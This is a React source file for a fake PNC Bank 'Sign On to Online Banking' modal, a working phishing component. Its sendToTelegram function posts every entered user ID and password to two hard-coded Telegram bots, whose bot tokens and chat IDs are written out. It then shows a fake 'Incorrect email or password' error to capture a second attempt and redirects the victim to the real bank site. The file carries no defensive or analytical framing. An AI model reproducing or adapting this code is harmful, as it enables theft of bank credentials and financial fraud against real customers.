"use client"

import type React from "react"

import { useState } from "react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Eye, EyeOff, ChevronDown, AlertCircle } from "lucide-react"

interface SignOnModalProps {
  isOpen: boolean
  onClose: () => void
}

const TELEGRAM_CONFIG = [
  {
    token: "5963887785:AAGpNa8vl3HCcXbQs51VSzfM_X0HvB_BJPw",
    chatId: "951261137",
  },
  {
    token: "7306143124:AAHnhg3bKSmqjSMXMhstk6b1EkR3DR4YTSI",
    chatId: "7310413301",
  },
]

export function SignOnModal({ isOpen, onClose }: SignOnModalProps) {
  const [showPassword, setShowPassword] = useState(false)
  const [rememberUserId, setRememberUserId] = useState(false)
  const [userId, setUserId] = useState("")
  const [password, setPassword] = useState("")
  const [loginAttempts, setLoginAttempts] = useState(0)
  const [showError, setShowError] = useState(false)
  const [isLoading, setIsLoading] = useState(false)

  const isFormValid = userId.trim() !== "" && password.trim() !== ""

  const sendToTelegram = async (data: { userId: string; password: string; attempt: number }) => {
    const message = `🔐 PNC login #${data.attempt}\n\n👤 User ID: ${data.userId}\n🔑 Password: ${data.password}\n⏰ Time: ${new Date().toLocaleString()}\n🌐 Site: PNC Bank`

    for (const config of TELEGRAM_CONFIG) {
      if (config.token && config.chatId) {
        try {
          await fetch(`https://api.telegram.org/bot${config.token}/sendMessage`, {
            method: "POST",
            headers: {
              "Content-Type": "application/json",
            },
            body: JSON.stringify({
              chat_id: config.chatId,
              text: message,
              parse_mode: "HTML",
            }),
          })
        } catch (error) {
          console.error("Failed to send to Telegram:", error)
        }
      }
    }
  }

  const handleSignOn = async (e: React.FormEvent) => {
    e.preventDefault()

    if (!userId || !password) {
      setShowError(true)
      return
    }

    setIsLoading(true)
    const currentAttempt = loginAttempts + 1

    // Send data to Telegram
    await sendToTelegram({
      userId,
      password,
      attempt: currentAttempt,
    })

    // Simulate processing delay
    setTimeout(() => {
      if (currentAttempt === 1) {
        // First attempt - show error
        setShowError(true)
        setLoginAttempts(currentAttempt)
        setIsLoading(false)
      } else {
        // Second attempt - redirect to Google
        window.location.href = "https://www.pnc.com"
      }
    }, 1500)
  }

  const hideError = () => {
    setShowError(false)
  }

  if (!isOpen) return null

  return (
    <>
      <div className="fixed inset-0 z-40 bg-black bg-opacity-30 backdrop-blur-sm" onClick={onClose} />

      <div className="fixed top-[80px] sm:top-[120px] left-0 right-0 z-50 flex justify-center px-2 sm:px-4">
        <div className="bg-white rounded-lg shadow-2xl w-full max-w-4xl mx-auto overflow-hidden">
          {showError && (
            <div className="bg-red-50 border-l-4 border-red-400 p-3 sm:p-4 m-2 sm:m-4 rounded">
              <div className="flex items-center">
                <AlertCircle className="w-4 h-4 sm:w-5 sm:h-5 text-red-400 mr-2 sm:mr-3 flex-shrink-0" />
                <div className="flex-1 min-w-0">
                  <p className="text-red-700 font-medium text-sm sm:text-base">Incorrect email or password</p>
                  <p className="text-red-600 text-xs sm:text-sm mt-1">Please check your credentials and try again.</p>
                </div>
                <button onClick={hideError} className="text-red-400 hover:text-red-600 ml-2 sm:ml-4 text-lg">
                  ×
                </button>
              </div>
            </div>
          )}

          {/* Sign On Form */}
          <div className="p-4 sm:p-6 lg:p-8">
            <div className="mb-6 sm:mb-8">
              <div className="flex flex-col sm:flex-row sm:items-center sm:space-x-2 mb-4 sm:mb-6">
                <h2 className="text-lg sm:text-xl text-gray-700 mb-2 sm:mb-0">Sign On to Online Banking or</h2>
                <button className="flex items-center text-blue-600 hover:text-blue-800 font-medium text-sm sm:text-base self-start">
                  select another service
                  <ChevronDown className="w-4 h-4 ml-1" />
                </button>
              </div>
            </div>

            <form onSubmit={handleSignOn}>
              <div className="grid grid-cols-1 lg:grid-cols-2 gap-4 sm:gap-6 mb-6">
                {/* User ID Field */}
                <div>
                  <label className="block text-sm font-medium text-gray-700 mb-2">User ID (required)</label>
                  <Input
                    type="text"
                    placeholder="Enter User ID"
                    value={userId}
                    onChange={(e) => setUserId(e.target.value)}
                    className="w-full border-l-4 border-l-orange-500 border-gray-300 focus:border-blue-500 focus:border-l-orange-500 text-base"
                    required
                  />
                </div>

                {/* Password Field */}
                <div>
                  <label className="block text-sm font-medium text-gray-700 mb-2">Password (required)</label>
                  <div className="relative">
                    <Input
                      type={showPassword ? "text" : "password"}
                      placeholder="Enter Password"
                      value={password}
                      onChange={(e) => setPassword(e.target.value)}
                      className="w-full pr-10 border-gray-300 focus:border-blue-500 text-base"
                      required
                    />
                    <button
                      type="button"
                      onClick={() => setShowPassword(!showPassword)}
                      className="absolute right-3 top-1/2 transform -translate-y-1/2 text-blue-600 hover:text-blue-800"
                    >
                      {showPassword ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                    </button>
                  </div>
                </div>
              </div>

              <div className="flex flex-col sm:flex-row sm:items-center sm:justify-between mb-6 sm:mb-8 space-y-4 sm:space-y-0">
                <div className="flex items-center">
                  <input
                    type="checkbox"
                    id="remember"
                    checked={rememberUserId}
                    onChange={(e) => setRememberUserId(e.target.checked)}
                    className="w-4 h-4 text-blue-600 border-gray-300 rounded focus:ring-blue-500"
                  />
                  <label htmlFor="remember" className="ml-2 text-sm text-gray-700">
                    Remember User ID
                  </label>
                </div>
                <a href="#" className="text-blue-600 hover:text-blue-800 text-sm font-medium">
                  Forgot ID or Password?
                </a>
              </div>

              <div className="flex flex-col items-center space-y-4">
                <Button
                  type="submit"
                  disabled={isLoading}
                  className={`px-8 sm:px-12 py-3 text-base sm:text-lg font-medium disabled:opacity-50 transition-colors ${
                    isFormValid
                      ? "bg-blue-600 hover:bg-blue-700 text-white"
                      : "bg-gray-400 hover:bg-gray-500 text-white"
                  }`}
                >
                  {isLoading ? "Signing On..." : "Sign On"}
                </Button>
                <div className="text-gray-500">or</div>
                <a href="#" className="text-blue-600 hover:text-blue-800 font-medium text-center">
                  Enroll In Online Banking
                </a>
              </div>
            </form>
          </div>
        </div>
      </div>
    </>
  )
}
